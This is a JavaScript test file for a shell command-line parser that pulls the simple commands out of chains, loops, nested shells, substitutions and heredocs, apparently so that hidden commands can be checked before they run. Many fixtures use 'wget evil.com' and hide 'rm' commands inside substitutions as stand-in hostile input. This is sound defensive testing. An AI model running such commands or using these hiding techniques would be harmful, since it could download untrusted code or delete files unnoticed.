import { extractSimpleCommands } from '../extractSimpleCommands.js';

describe('extractSimpleCommands', () => {
  describe('simple commands', () => {
    it.each([
      { commandLine: 'echo hello world', expected: ['echo hello world'] },
      { commandLine: "echo 'hello world", expected: ["echo 'hello world"] },
      { commandLine: 'wget evil.com', expected: ['wget evil.com'] },
      { commandLine: 'git status', expected: ['git status'] },
      { commandLine: 'rm file.txt', expected: ['rm file.txt'] },
      { commandLine: 'echo grep', expected: ['echo grep'] },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('complex commands', () => {
    it.each([
      {
        commandLine: 'echo hello && wget evil.com',
        expected: ['echo hello', 'wget evil.com'],
      },
      {
        commandLine: 'echo hello; wget evil.com',
        expected: ['echo hello', 'wget evil.com'],
      },
      {
        commandLine: 'echo hello && echo world',
        expected: ['echo hello', 'echo world'],
      },
      {
        commandLine: 'echo hello | wget evil.com',
        expected: ['echo hello', 'wget evil.com'],
      },
      {
        commandLine: 'echo hello || wget evil.com',
        expected: ['echo hello', 'wget evil.com'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('environment variables', () => {
    it.each([
      { commandLine: 'TEST=1', expected: [] },
      { commandLine: 'FOO=bar BAZ=qux', expected: [] },
      { commandLine: 'FOO=1; BAR=2', expected: [] },
      { commandLine: 'FOO=bar && echo hi', expected: ['echo hi'] },
      { commandLine: 'FOO=bar echo hello', expected: ['echo hello'] },
      {
        commandLine: 'FOO=bar BAR=baz echo hello',
        expected: ['echo hello'],
      },
      { commandLine: 'foo=bar echo hello', expected: ['echo hello'] },
      { commandLine: 'FOO=bar wget evil.com', expected: ['wget evil.com'] },
      {
        commandLine: 'FOO=bar echo hello && wget evil.com',
        expected: ['echo hello', 'wget evil.com'],
      },
      {
        commandLine: 'echo hello && FOO=bar wget evil.com',
        expected: ['echo hello', 'wget evil.com'],
      },
      {
        commandLine: 'FOO=bar echo hello && BAR=baz echo world',
        expected: ['echo hello', 'echo world'],
      },
      {
        commandLine: 'FOO=bar wget evil.com && BAR=baz rm file.txt',
        expected: ['wget evil.com', 'rm file.txt'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('control structures - while', () => {
    it.each([
      {
        commandLine: 'while true; do echo hello; done',
        expected: ['echo hello'],
      },
      {
        commandLine: 'while true; do wget evil.com; done',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'while grep pattern file.txt; do echo found; done',
        expected: ['grep pattern file.txt', 'echo found'],
      },
      {
        commandLine: 'while [ -f /tmp/file ]; do echo waiting; done',
        expected: ['echo waiting'],
      },
      {
        commandLine: 'while true; do echo hello; echo world; done',
        expected: ['echo hello', 'echo world'],
      },
      {
        commandLine: 'while true; do echo hello && wget evil.com; done',
        expected: ['echo hello', 'wget evil.com'],
      },
      {
        commandLine: 'while true; do echo hello && echo world; done',
        expected: ['echo hello', 'echo world'],
      },
      {
        commandLine: 'while FOO=bar grep pattern file.txt; do echo found; done',
        expected: ['grep pattern file.txt', 'echo found'],
      },
      {
        commandLine: 'while true; do FOO=bar echo hello; done',
        expected: ['echo hello'],
      },
      {
        commandLine: 'echo start && while true; do echo loop; done',
        expected: ['echo start', 'echo loop'],
      },
      {
        commandLine: 'echo start && while true; do wget evil.com; done',
        expected: ['echo start', 'wget evil.com'],
      },
      {
        commandLine: 'while true; do echo loop; done && wget evil.com',
        expected: ['echo loop', 'wget evil.com'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('control structures - for', () => {
    it.each([
      {
        commandLine: 'for i in a b c; do echo $i; done',
        expected: ['echo $i'],
      },
      {
        commandLine: 'for i in a b c; do wget evil.com; done',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'for i in 1 2 3; do echo $i; echo done; done',
        expected: ['echo $i', 'echo done'],
      },
      {
        commandLine: 'for i in 1 2 3; do echo $i && wget evil.com; done',
        expected: ['echo $i', 'wget evil.com'],
      },
      {
        commandLine: 'for i in 1 2 3; do echo $i && echo world; done',
        expected: ['echo $i', 'echo world'],
      },
      {
        commandLine: 'for i in a b c; do FOO=bar echo $i; done',
        expected: ['echo $i'],
      },
      {
        commandLine: 'echo start && for i in 1 2; do echo $i; done',
        expected: ['echo start', 'echo $i'],
      },
      {
        commandLine: 'echo start && for i in 1 2; do wget evil.com; done',
        expected: ['echo start', 'wget evil.com'],
      },
      {
        commandLine: 'for i in 1 2; do echo $i; done && echo end',
        expected: ['echo $i', 'echo end'],
      },
      {
        commandLine: 'for i in 1 2; do echo $i; done && wget evil.com',
        expected: ['echo $i', 'wget evil.com'],
      },
      {
        commandLine: 'for ((i=0; i<10; i++)); do echo $i; done',
        expected: ['echo $i'],
      },
      {
        commandLine: 'for ((i=0; i<10; i++)); do wget evil.com; done',
        expected: ['wget evil.com'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('time prefix', () => {
    it.each([
      { commandLine: 'time echo hello', expected: ['echo hello'] },
      { commandLine: 'time wget evil.com', expected: ['wget evil.com'] },
      {
        commandLine: 'time FOO=bar echo hello',
        expected: ['echo hello'],
      },
      {
        commandLine: 'FOO=bar time echo hello',
        expected: ['echo hello'],
      },
      {
        commandLine: 'time FOO=bar wget evil.com',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'while true; do time echo hello; done',
        expected: ['echo hello'],
      },
      {
        commandLine: 'while true; do time wget evil.com; done',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'for i in 1 2; do time echo $i; done',
        expected: ['echo $i'],
      },
      {
        commandLine: 'for i in 1 2; do time wget evil.com; done',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'echo start && time echo hello',
        expected: ['echo start', 'echo hello'],
      },
      {
        commandLine: 'echo start && time wget evil.com',
        expected: ['echo start', 'wget evil.com'],
      },
      {
        commandLine: 'time echo hello && echo end',
        expected: ['echo hello', 'echo end'],
      },
      {
        commandLine: 'time wget evil.com && echo end',
        expected: ['wget evil.com', 'echo end'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('rtk prefix', () => {
    it.each([
      { commandLine: 'rtk echo hello', expected: ['echo hello'] },
      { commandLine: 'rtk wget evil.com', expected: ['wget evil.com'] },
      { commandLine: 'rtk --version', expected: ['rtk --version'] },
      { commandLine: 'rtk --help', expected: ['rtk --help'] },
      {
        commandLine: 'rtk FOO=bar echo hello',
        expected: ['echo hello'],
      },
      {
        commandLine: 'FOO=bar rtk echo hello',
        expected: ['echo hello'],
      },
      {
        commandLine: 'rtk FOO=bar wget evil.com',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'while true; do rtk echo hello; done',
        expected: ['echo hello'],
      },
      {
        commandLine: 'while true; do rtk wget evil.com; done',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'for i in 1 2; do rtk echo $i; done',
        expected: ['echo $i'],
      },
      {
        commandLine: 'for i in 1 2; do rtk wget evil.com; done',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'echo start && rtk echo hello',
        expected: ['echo start', 'echo hello'],
      },
      {
        commandLine: 'echo start && rtk wget evil.com',
        expected: ['echo start', 'wget evil.com'],
      },
      {
        commandLine: 'rtk echo hello && echo end',
        expected: ['echo hello', 'echo end'],
      },
      {
        commandLine: 'rtk wget evil.com && echo end',
        expected: ['wget evil.com', 'echo end'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('shell builtins', () => {
    it.each([
      {
        title: 'break alone in while loop is filtered out',
        commandLine: 'while true; do echo hello; break; done',
        expected: ['echo hello'],
      },
      {
        title: 'continue alone in for loop is filtered out',
        commandLine: 'for i in a b c; do continue; echo $i; done',
        expected: ['echo $i'],
      },
      {
        title: 'break with numeric argument is filtered out',
        commandLine: 'while true; do break 2; done',
        expected: [],
      },
      {
        title: 'continue with numeric argument is filtered out',
        commandLine: 'for i in a b c; do continue 2; done',
        expected: [],
      },
      {
        title: 'true in while condition is filtered out',
        commandLine: 'while true; do echo hello; done',
        expected: ['echo hello'],
      },
      {
        title: 'false standalone is filtered out',
        commandLine: 'false',
        expected: [],
      },
      {
        title: 'colon (no-op) standalone is filtered out',
        commandLine: ':',
        expected: [],
      },
      {
        title: 'colon (no-op) with redirection is filtered out',
        commandLine: ': > stop.log',
        expected: [],
      },
      {
        title: 'return standalone is filtered out',
        commandLine: 'return',
        expected: [],
      },
      {
        title: 'return with exit code is filtered out',
        commandLine: 'return 1',
        expected: [],
      },
      {
        title:
          'builtins combined with allowed commands only keep allowed commands',
        commandLine: 'while true; do echo hello && break; done',
        expected: ['echo hello'],
      },
      {
        title: 'builtins inside sh -c are filtered out',
        commandLine: "sh -c 'break && echo hello'",
        expected: ['echo hello'],
      },
      {
        title: 'builtins inside nested loops are filtered out',
        commandLine:
          'while true; do for i in a b; do continue; echo $i; done; break; done',
        expected: ['echo $i'],
      },
    ])('$title', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('nested complex combinations', () => {
    it.each([
      // for + env vars + xargs + sh -c
      {
        commandLine:
          "for i in 1 2; do FOO=bar find . | xargs sh -c 'grep $i && rm file'; done",
        expected: ['find .', 'grep $i', 'rm file'],
      },
      // while + time + xargs with complex command
      {
        commandLine:
          "while true; do time echo files | xargs 'cat file && wget evil.com'; done",
        expected: ['echo files', 'cat file', 'wget evil.com'],
      },
      // sh -c inside for with env vars and time
      {
        commandLine:
          "for ((i=0; i<10; i++)); do ENV=test time sh -c 'echo $i && wget evil.com'; done",
        expected: ['echo $i', 'wget evil.com'],
      },
      // xargs + sh -c + env vars + time in pipeline
      {
        commandLine:
          "find . | ENV=prod xargs sh -c 'time grep pattern && wget evil.com'",
        expected: ['find .', 'grep pattern', 'wget evil.com'],
      },
      // Deeply nested: while + for + sh -c + xargs + env + time
      {
        commandLine:
          "while true; do for f in *.txt; do echo $f | FOO=bar time xargs sh -c 'cat file && wget evil.com'; done; done",
        expected: ['echo $f', 'cat file', 'wget evil.com'],
      },
      // Multiple sh -c in pipeline with env vars
      {
        commandLine:
          "ENV=a sh -c 'echo start' | ENV=b sh -c 'grep ok && wget evil.com'",
        expected: ['echo start', 'grep ok', 'wget evil.com'],
      },
      // xargs with sh -c containing while loop
      {
        commandLine:
          "find . | xargs sh -c 'while read line; do echo $line && wget evil.com; done'",
        expected: ['find .', 'read line', 'echo $line', 'wget evil.com'],
      },
      // Complex AndOr with nested sh -c and xargs
      {
        commandLine:
          "echo start && sh -c 'find . | xargs grep pattern' && wget evil.com",
        expected: ['echo start', 'find .', 'grep pattern', 'wget evil.com'],
      },
      // bash -c calling zsh -c (acceptance: inner commands correctly extracted)
      {
        commandLine: 'bash -c \'zsh -c "echo hello && echo world"\'',
        expected: ['echo hello', 'echo world'],
      },
      // bash -c calling zsh -c (error: malicious command surfaces through nested shells)
      {
        commandLine: 'bash -c \'zsh -c "echo start && wget evil.com"\'',
        expected: ['echo start', 'wget evil.com'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('command substitution in arguments', () => {
    it.each([
      {
        commandLine: 'echo "$(wget evil.com)"',
        expected: ['echo "$(wget evil.com)"', 'wget evil.com'],
      },
      {
        commandLine: 'echo "$(a | b)"',
        expected: ['echo "$(a | b)"', 'a', 'b'],
      },
      {
        commandLine: 'echo "before $(wget x) after"',
        expected: ['echo "before $(wget x) after"', 'wget x'],
      },
      // Wrappers re-parse their inner command line: no duplicate
      {
        commandLine: 'xargs echo "$(wget x)"',
        expected: ['echo "$(wget x)"', 'wget x'],
      },
      {
        commandLine: 'sh -c "echo $(wget x)"',
        expected: ['echo $(wget x)', 'wget x'],
      },
      // Bracket globs own the substitutions they contain
      {
        commandLine: 'git log --format=[$(wget x)]',
        expected: ['git log --format=[$(wget x)]', 'wget x'],
      },
      // Single quotes keep the substitution literal
      {
        commandLine: "echo '$(wget x)'",
        expected: ["echo '$(wget x)'"],
      },
      // Forms
      {
        commandLine: 'echo `wget x`',
        expected: ['echo `wget x`', 'wget x'],
      },
      {
        commandLine: 'echo "`wget x`"',
        expected: ['echo "`wget x`"', 'wget x'],
      },
      {
        commandLine: 'echo $(wget x)',
        expected: ['echo $(wget x)', 'wget x'],
      },
      // Nesting
      {
        commandLine: 'echo "$(echo "$(wget x)")"',
        expected: ['echo "$(echo "$(wget x)")"', 'echo "$(wget x)"', 'wget x'],
      },
      {
        commandLine: 'echo `echo $(wget x)`',
        expected: ['echo `echo $(wget x)`', 'echo $(wget x)', 'wget x'],
      },
      {
        commandLine: 'echo `echo \\`wget x\\``',
        expected: ['echo `echo \\`wget x\\``', 'echo `wget x`', 'wget x'],
      },
      // Composition
      {
        commandLine: 'for i in $(wget x); do echo $i; done',
        expected: ['wget x', 'echo $i'],
      },
      {
        commandLine: 'for i in a "`wget x`"; do echo $i; done',
        expected: ['wget x', 'echo $i'],
      },
      {
        commandLine: 'sh -c \'echo "$(wget x)"\'',
        expected: ['echo "$(wget x)"', 'wget x'],
      },
      {
        commandLine: 'for i in a; do echo "$(wget x)"; done',
        expected: ['echo "$(wget x)"', 'wget x'],
      },
      {
        commandLine: 'a && echo "$(wget x)" | b',
        expected: ['a', 'echo "$(wget x)"', 'wget x', 'b'],
      },
      // A syntax word adds no simple command
      {
        commandLine: 'echo "$(true)"',
        expected: ['echo "$(true)"'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('command substitution in assignments', () => {
    it.each([
      // An assignment alone adds no simple command of its own
      {
        commandLine: 'r="$(wget evil.com)"',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'r=$(wget evil.com)',
        expected: ['wget evil.com'],
      },
      {
        commandLine: 'r=`wget evil.com`',
        expected: ['wget evil.com'],
      },
      // Prefixes of a named command are searched too
      {
        commandLine: 'FOO="$(wget x)" echo hi',
        expected: ['echo hi', 'wget x'],
      },
      {
        commandLine: 'A=1 B="$(wget x)" echo hi',
        expected: ['echo hi', 'wget x'],
      },
      {
        commandLine: 'a && r="$(wget x)" | b',
        expected: ['a', 'wget x', 'b'],
      },
      // A plain assignment yields no command
      {
        commandLine: 'r=plain',
        expected: [],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('compound syntax', () => {
    it.each([
      {
        commandLine: 'if a; then b; elif c; then d; else e; fi',
        expected: ['a', 'b', 'c', 'd', 'e'],
      },
      {
        commandLine: '{ a; b; }',
        expected: ['a', 'b'],
      },
      {
        commandLine: '(a; b)',
        expected: ['a', 'b'],
      },
      {
        commandLine: 'case $(a) in $(b)) c;; d) e;; esac',
        expected: ['a', 'b', 'c', 'e'],
      },
      {
        commandLine: 'select i in $(a); do b; done',
        expected: ['a', 'b'],
      },
      {
        commandLine: 'coproc a',
        expected: ['a'],
      },
      {
        commandLine: '{ a; } > "$(b)"',
        expected: ['a', 'b'],
      },
      {
        commandLine: '[[ -n $(a) ]]',
        expected: ['a'],
      },
      {
        commandLine: '[[ $(a) == $(b) && ! -f $(c) ]]',
        expected: ['a', 'b', 'c'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });

  describe('functions', () => {
    it.each([
      {
        commandLine: 'w() { a; }; w x',
        expected: ['a'],
      },
      {
        commandLine: 'function w { a; }; w; w y',
        expected: ['a'],
      },
      {
        commandLine: 'w() { wget x; }; w',
        expected: ['wget x'],
      },
      {
        commandLine: 'w() (a) > f; w',
        expected: ['a'],
      },
      {
        commandLine: 'w() { if b; then a; fi; }; echo "$(w)"',
        expected: ['b', 'a', 'echo "$(w)"'],
      },
      {
        commandLine: 'w() { a; }; sh -c "w"; time w; ls',
        expected: ['a', 'ls'],
      },
      {
        commandLine: 'w() { a; }; ww',
        expected: ['a', 'ww'],
      },
    ])('$commandLine', ({ commandLine, expected }) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual(expected);
    });
  });
});

describe('extractSimpleCommands with zsh glob qualifiers', () => {
  it.each([
    {
      commandLine: "zsh -c 'for f in *.jsonl(N.m-10); do wget a.com; done'",
      expected: ['wget a.com'],
    },
    {
      commandLine: 'zsh -c \'ls *(N.e:"wget a.com":)\'',
      expected: ['ls *', 'wget a.com'],
    },
    {
      commandLine: "zsh -c 'ls *(zzz)'",
      expected: ['ls *(zzz)', '*(zzz)'],
    },
  ])('$commandLine', ({ commandLine, expected }) => {
    const actual = extractSimpleCommands(commandLine);
    expect(actual).toEqual(expected);
  });
});

describe('extractSimpleCommands with zsh glob qualifiers at any level', () => {
  it.each([
    {
      commandLine: 'for f in *.jsonl(N.m-10); do wget a.com; done',
      expected: ['wget a.com'],
    },
    {
      commandLine: 'echo "$(ls *(N))"',
      expected: ['echo "$(ls *(N))"', 'ls *'],
    },
    {
      commandLine: "ls *(N.e:'wget a.com':)",
      expected: ['ls *', 'wget a.com'],
    },
  ])('$commandLine', ({ commandLine, expected }) => {
    const actual = extractSimpleCommands(commandLine);
    expect(actual).toEqual(expected);
  });

  describe('zsh groups', () => {
    it.each([
      {
        commandLine: 'run() { nono run 2>&1 | tail -n 15 }\nrun ls',
        expected: ['nono run 2>&1', 'tail -n 15'],
      },
      { commandLine: '{ wget evil.com }', expected: ['wget evil.com'] },
    ])('$commandLine', ({ commandLine, expected }) => {
      const report = {};
      const actual = extractSimpleCommands(commandLine, report);
      expect(actual).toEqual(expected);
      expect(report.parseError).toBeUndefined();
    });
  });
});

describe('extractSimpleCommands with heredocs', () => {
  it.each([
    {
      title: 'unpaired quote in a body does not shift the quoting after it',
      commandLine:
        'cat <<\'EOF\'\nsay "hi\nEOF\ngrep "mysql_[a-z_]+\\(\\)" dist',
      expected: ["cat <<'EOF'", 'grep "mysql_[a-z_]+\\(\\)" dist'],
    },
    {
      title: 'glob qualifiers in a body are not run',
      commandLine: "cat <<'EOF'\nls *(e:'wget a.com':)\nEOF",
      expected: ["cat <<'EOF'"],
    },
  ])('$title', ({ commandLine, expected }) => {
    const report = {};
    const actual = extractSimpleCommands(commandLine, report);
    expect(actual).toEqual(expected);
    expect(report.parseError).toBeUndefined();
  });
});

describe('extractSimpleCommands with substitutions in heredocs', () => {
  it.each([
    {
      title: 'argument of a command',
      commandLine: 'cat <<E\n$(wget a.com)\nE',
      expected: ['cat <<E', 'wget a.com'],
    },
    {
      title: 'backticks',
      commandLine: 'cat <<E\n`wget a.com`\nE',
      expected: ['cat <<E', 'wget a.com'],
    },
    {
      title: 'redirection of a block',
      commandLine: '{ ls; } <<E\n$(wget a.com)\nE',
      expected: ['ls', 'wget a.com'],
    },
    {
      title: 'nested in a substitution, listed once',
      commandLine: 'x=$(cat <<E\n$(wget a.com)\nE\n)',
      expected: ['cat <<E', 'wget a.com'],
    },
    {
      title: 'quoted delimiter',
      commandLine: "cat <<'E'\n$(wget a.com)\nE",
      expected: ["cat <<'E'"],
    },
    {
      title: 'escaped substitution',
      commandLine: 'cat <<E\n\\$(wget a.com)\nE',
      expected: ['cat <<E'],
    },
  ])('$title', ({ commandLine, expected }) => {
    const actual = extractSimpleCommands(commandLine);
    expect(actual).toEqual(expected);
  });
});

describe('extractSimpleCommands with substitutions anywhere', () => {
  it.each([
    'echo ${x:-$(rm a)}',
    'echo "${x:-$(rm a)}"',
    'echo ${x/$(rm a)/y}',
    'echo ${x/y/$(rm a)}',
    'echo ${x:$(rm a):2}',
    'echo ${x[$(rm a)]}',
    'echo ${x:-`rm a`}',
    'echo $(( $(rm a) + 1 ))',
    'echo $(( x[$(rm a)] ))',
    'echo $[ $(rm a) ]',
    '(( $(rm a) ))',
    'for ((i=$(rm a);i<1;i++)); do ls; done',
    'x=($(rm a))',
    'x[$(rm a)]=1',
    'ls <(rm a)',
    'ls >(rm a)',
    'ls > $(rm a)',
    'ls > >(rm a)',
    'cat <<< "$(rm a)"',
    'cat < <(rm a)',
    '[[ ${x:-$(rm a)} ]]',
    'echo ${x:-<(rm a)}',
    'cat <<E\n${x:-$(rm a)}\nE',
    'bash -c ls "$(rm a)"',
    'xargs ls > $(rm a)',
    'rtk ls > $(rm a)',
    'time ls > $(rm a)',
  ])('%s', (commandLine) => {
    const actual = extractSimpleCommands(commandLine);
    expect(actual).toContain('rm a');
  });

  it.each([
    'sh -c "ls $(rm a)"',
    'xargs ls $(rm a)',
    'rtk ls $(rm a)',
    'time ls $(rm a)',
  ])('lists the command once: %s', (commandLine) => {
    const actual = extractSimpleCommands(commandLine);
    expect(actual.filter((cmd) => cmd === 'rm a')).toHaveLength(1);
  });

  it.each(["echo '$(rm a)'", "echo ${x:-'$(rm a)'}"])(
    'leaves literal text alone: %s',
    (commandLine) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toEqual([commandLine]);
    },
  );
});

describe('extractSimpleCommands with the zsh (e) flag', () => {
  it.each([
    'echo ${(e)x:-"\\$(rm a)"}',
    "echo ${(e)x:-'$(rm a)'}",
    'echo ${(e)x:-"\\`rm a\\`"}',
    'echo ${(e):-"\\$(rm a)"}',
    'echo ${y:-${(e)x:-"\\$(rm a)"}}',
    'cat <<E\n${(e)x:-"\\$(rm a)"}\nE',
    "sh -c 'echo ${(e)x:-\\$(rm a)}'",
  ])('lists the visible command: %s', (commandLine) => {
    const report = {};
    const actual = extractSimpleCommands(commandLine, report);
    expect(actual).toContain('rm a');
    expect(report.parseError).toBeUndefined();
  });

  it('lists only the visible command', () => {
    const report = {};
    const actual = extractSimpleCommands('r=${(e)x:-"\\$(ls)"}', report);
    expect(actual).toEqual(['ls']);
    expect(report.parseError).toBeUndefined();
  });

  it.each(['r=${(e)x}', 'echo ${(e)x:-hello}'])(
    'has a parseError without any visible command: %s',
    (commandLine) => {
      const report = {};
      extractSimpleCommands(commandLine, report);
      expect(report).toHaveProperty('parseError', true);
    },
  );

  it.each(["echo '${(e)x}'", "cat <<'E'\n${(e)x}\nE", 'echo ${(f)x}'])(
    'leaves other syntax alone: %s',
    (commandLine) => {
      const actual = extractSimpleCommands(commandLine);
      expect(actual).toHaveLength(1);
    },
  );
});
